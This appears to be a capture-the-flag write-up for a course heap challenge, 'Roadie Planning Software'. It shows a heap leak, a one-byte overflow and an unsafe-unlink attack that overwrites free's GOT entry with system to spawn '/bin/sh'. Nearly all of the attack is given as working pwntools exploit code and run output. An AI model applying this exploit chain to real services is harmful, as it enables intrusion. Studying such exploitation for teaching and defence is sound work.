# one for the road(ie)...

```
--------------------------------------------------------------------------------
                         Roadie Planning Software v2600
--------------------------------------------------------------------------------

1. Create instrument container
2. Fill instrument container
3. View container contents
4. Free instrument container
5. Exit

Enter your choice:
```

Our goal here is to achieve a GOT overwrite using an "unsafe unlink" attack.  A vulnerability in the way glibc handles deletion from a linked list allows us to write to arbitrary memory locations by manipulating a linked list node's `fd` and `bk` pointers.

Throughout the program, heap locations are stored in a list (referred to as `chunklist` for the remainder of this writeup).  This list itself is on the heap.  Additionally, we will need to know the location of our "fake chunk" in memory.  Thus, we need a heap leak.  Thankfully, the program conveniently hands us a heap leak in an error message if we try to view the 0th container.

```
Enter your choice: 3

Enter container number (1-0): 0

Invalid container number. Please try again.

Error detected at 0x2246010
```

This is easily captured in `pwntools`.

```py
log.info("Leaking heap address")

p.sendline(b'3')
sleep(1)
p.sendline(b'0')

p.recvuntil(b'Error detected at ')
chunkslist = int(p.recvline().strip(), 16)

log.success(f"Chunks list leaked at: {hex(chunkslist)}")
```

Our next step is to fill up `chunklist` by making 5 allocations.

```py
log.info("Allocating 5 chunks")
for i in range(5):
    p.recvuntil(b'choice: ')
    p.sendline(b'1')
```

By this point, there are 6 allocated chunks on the heap (including `chunklist`), with `chunklist` at the top.  Observe the following decompiled code for `fill_container()`.

```c
void fill_container(char** chunklist, int num_chunks) {
    printf("\nEnter container number (1-%d): ", num_chunks);
    
    char buf[0xa8];
    read(stdin, buf, 0x9b);
    
    int container_num;
    scanf(buf, "%d", &container_num);
    container_num --;
    
    if (container_num < 0 || container_num >= num_chunks) {
        puts("\nInvalid container number.  Please try again.");
    }
    else {
        puts("\nEnter instrument to put in container: ");
        read(stdin, chunklist[container_num], 0x99);
        printf("\ninstrument container %d filled with data.\n", container_num + 1);
    }
}
```

Given that each chunk is allocated with `0x98` bytes, and `fill_container()` reads `0x99` bytes, we have a one byte overwrite into an adjacent chunk on the heap, allowing us to overwrite the `prev_size` field in the metadata.

When `free`ing a chunk on the heap, glibc will check to see if it is adjacent to another free chunk by looking `prev_size` bytes above the chunk to be freed.  If it sees another free chunk, it will coalesce them as one larger free chunk, and remove the previous chunk from its bin (linked list).  Since we can overwrite the `prev_size` field of the chunk ahead of the one we control, we can write two key pieces of information into the metadata:

1. The previous chunk is free and should be coalesced/unlinked
2. Exactly where to look for the previous chunk's metadata

In the payload of chunk 4, create a fake chunk with `fd` and `bk` pointers that go to `chunklist`, and overwrite the following chunk's `prev_size` field appropriately.

```py
fake_chunk  = p64(0)
fake_chunk += p64(0x91)             # real size - 0xa {size of metadata} | 1 {prev_in_use = 1}
fake_chunk += p64(chunkslist)       # fake bk
fake_chunk += p64(chunkslist + 8)   # fake fd
fake_chunk += cyclic(0x90 - len(fake_chunk))
fake_chunk += p64(0x90)
fake_chunk += p8(0xa0)              # sz | 0x0 {prev_in_use = 0}

log.info("Writing fake chunk to chunk 4")
p.sendline(b'2')
p.sendline(b'4')
p.send(fake_chunk)
```

Now, when we free chunk 5, glibc will attempt to unlink chunk 4, writing the address of `chunklist[0]` to `chunklist[3]`.  Now we can edit chunk 4 (`chunklist[3]`) to read/write anywhere through chunk 1.

To leak `puts`, write `e.got['puts']` into chunk 4, then view chunk 1.

```py
log.info("Overwriting chunks[1] with e.got['puts']")

p.sendline(b'2')
p.sendline(b'4')
p.sendline(p64(e.got['puts']))

log.info("Leaking libc.sym['puts']")

p.sendline(b'3')
p.sendline(b'1')

p.recvuntil(b'contents:\n')
puts = int.from_bytes(p.recvline().strip(), 'little')

log.success(f"libc.sym['puts'] leaked at: {hex(puts)}")

libc.address = puts - libc.sym['puts']

log.success(f"libc.address calculated at: {hex(libc.address)}")
```

Now that we have libc, we need to find a way to call `system("/bin/sh")`.  Here is my strategy:

1. Overwrite `e.got['free']` with `libc.sym['system']`
2. Write "/bin/sh" into a chunk
3. "free" the chunk, thus calling `system("/bin/sh")`

```py
log.info("Overwriting chunks[1] with e.got['free']")

p.sendline(b'2')
p.sendline(b'4')
p.send(p64(e.got['free']))

log.info("Overwriting e.got['free'] with libc.sym['system']")

p.sendline(b'2')
p.sendline(b'1')
p.send(p64(libc.sym['system']))

log.info("Writing \"/bin/sh\\00\" to chunks[2]")

p.sendline(b'2')
p.sendline(b'2')
p.send(b'/bin/sh\00')

log.info("\"free\"ing chunks[2]")

p.sendline(b'4')
p.sendline(b'2')
```

```
[+] Opening connection to cse4850-road.chals.io on port 443: Done
[*] Leaking heap address
[+] Chunks list leaked at: 0xfe1010
[*] Allocating 5 chunks
[*] Writing fake chunk to chunk 4
[*] Freeing chunk 5
[*] Overwriting chunks[1] with e.got['puts']
[*] Leaking libc.sym['puts']
[+] libc.sym['puts'] leaked at: 0x7f34dedf5690
[+] libc.address calculated at: 0x7f34ded86000
[*] Overwriting chunks[1] with e.got['free']
[*] Overwriting e.got['free'] with libc.sym['system']
[*] Writing "/bin/sh\00" to chunks[2]
[*] "free"ing chunks[2]
[*] Switching to interactive mode

$ cat flag.txt
flag{stay_hungry_stay_f00lish}
```
